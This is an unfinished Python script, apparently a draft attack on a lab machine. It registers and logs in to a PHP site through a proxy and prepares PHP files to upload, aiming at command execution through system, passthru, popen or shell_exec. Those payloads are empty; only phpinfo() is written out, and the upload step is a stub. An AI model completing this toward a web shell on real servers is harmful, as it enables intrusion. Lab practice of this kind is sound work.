import requests

ADDRESS = "http://10.129.229.189:8080"

BASE_URL = "http://10.129.229.189:8080/login.php"

REGISTER_URL = "http://10.129.229.189:8080/register.php"

PROXIE = {
    "http" : "127.0.0.1:8080"
}

DATA = {
        "username" : "antonie123567910111213512",
        "password" : "hacker1234",
        "confirm_password" : "hacker1234"
    }

REGISTER_DATA = {
    "username" : "antonie123567910111213512",
     "password" : "hacker1234"
}

def user_register(REGISTER_URL,DATA):
    register_request = requests.post(REGISTER_URL,data=DATA, proxies=PROXIE)
    print(register_request.text)

def login(BASE_URL,DATA):
    login_request = requests.post(BASE_URL,data=REGISTER_DATA, allow_redirects=False, proxies=PROXIE)
    main_url = login_request.headers['Location']
    cookie = login_request.cookies.get('PHPSESSID')
    return main_url, cookie

def create_php_file(script, extension, dangerous_function=""):
    payload = ""
    filename = ""
    match script:
        case "phpinfo":
            payload = """<?php phpinfo();?>"""
            filename = "phpinfo"
        case "command":
            filename = "cmd"
            match dangerous_function:
                case "system":
                    payload = """<?php phpinfo(); ?>"""
                case "passthru":
                    payload = ""
                case "popen":
                    payload = ""
                case "shell_exec":
                    payload = ""
    return payload.encode()

def upload_file(main_url, encoded_payload, cookie):
    elaborated_cookie = { "PHPSESSID" : f"{cookie}"}



    
def main():
    user_register(REGISTER_URL,DATA)
    #main_url, cookie = login(BASE_URL,DATA)
    #print(cookie)
    ##encoded_payload = create_php_file("phpinfo", "phar")
    ##upload_file(main_url, encoded_payload, cookie)

    
if __name__ == '__main__':
    main()





